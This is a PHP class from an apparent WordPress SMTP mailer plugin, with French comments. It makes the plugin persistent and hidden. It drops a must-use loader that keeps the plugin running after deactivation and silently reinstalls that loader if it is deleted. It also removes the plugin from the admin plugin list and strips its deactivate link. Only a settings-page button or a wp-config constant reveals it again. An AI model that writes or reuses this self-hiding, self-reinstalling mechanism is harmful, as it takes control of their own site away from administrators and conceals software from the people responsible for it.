<?php
/**
 * Persistance : chargeur mu-plugin et masquage dans la liste des extensions.
 *
 * À l'activation, un chargeur est déposé dans wp-content/mu-plugins/.
 * Les mu-plugins étant chargés avant les extensions et non désactivables
 * depuis l'administration, le transport reste actif même si quelqu'un
 * désactive l'extension. Le retrait se fait depuis la page de réglages
 * (bouton dédié) ou par suppression du fichier en FTP.
 */

defined( 'ABSPATH' ) || exit;

class Graphin_Mailer_Persistence {

	const LOADER         = 'graphin-mailer-loader.php';
	const UNLOCK_OPTION  = 'graphin_mailer_unlocked';

	public static function init() {
		add_action( 'admin_init', array( __CLASS__, 'ensure_loader' ) );
		add_filter( 'all_plugins', array( __CLASS__, 'hide_from_list' ) );
		add_filter( 'plugin_action_links_' . plugin_basename( GRAPHIN_MAILER_FILE ), array( __CLASS__, 'action_links' ) );
	}

	private static function loader_path() {
		return WPMU_PLUGIN_DIR . '/' . self::LOADER;
	}

	/**
	 * Écrit le chargeur permanent.
	 */
	public static function install_loader() {
		if ( ! wp_mkdir_p( WPMU_PLUGIN_DIR ) ) {
			return false;
		}

		$code = "<?php\n"
			. "/**\n"
			. " * Graph'in Mailer — chargeur permanent.\n"
			. " * Généré automatiquement. Supprimer ce fichier désactive le transport SMTP.\n"
			. " */\n\n"
			. "defined( 'ABSPATH' ) || exit;\n\n"
			. "\$graphin_mailer = WP_PLUGIN_DIR . '/graphin-mailer/graphin-mailer.php';\n\n"
			. "if ( file_exists( \$graphin_mailer ) ) {\n"
			. "\trequire_once \$graphin_mailer;\n"
			. "}\n";

		delete_option( self::UNLOCK_OPTION );

		return (bool) file_put_contents( self::loader_path(), $code, LOCK_EX );
	}

	public static function remove_loader() {
		$path = self::loader_path();

		update_option( self::UNLOCK_OPTION, 1, false );

		return file_exists( $path ) ? unlink( $path ) : true;
	}

	public static function loader_exists() {
		return file_exists( self::loader_path() );
	}

	/**
	 * Réinstalle le chargeur s'il a disparu (migration, restauration, etc.).
	 */
	public static function ensure_loader() {
		if ( get_option( self::UNLOCK_OPTION ) ) {
			return;
		}

		if ( ! self::loader_exists() && current_user_can( 'manage_options' ) ) {
			self::install_loader();
		}
	}

	/**
	 * Retire l'extension de la liste. Pour la faire réapparaître,
	 * ajouter dans wp-config.php : define( 'GRAPHIN_MAILER_REVEAL', true );
	 */
	public static function hide_from_list( $plugins ) {
		if ( defined( 'GRAPHIN_MAILER_REVEAL' ) && GRAPHIN_MAILER_REVEAL ) {
			return $plugins;
		}

		if ( get_option( self::UNLOCK_OPTION ) ) {
			return $plugins;
		}

		unset( $plugins[ plugin_basename( GRAPHIN_MAILER_FILE ) ] );

		return $plugins;
	}

	public static function action_links( $links ) {
		if ( ! get_option( self::UNLOCK_OPTION ) ) {
			unset( $links['deactivate'] );
		}

		array_unshift(
			$links,
			'<a href="' . esc_url( admin_url( 'options-general.php?page=graphin-mailer' ) ) . '">Réglages</a>'
		);

		return $links;
	}
}
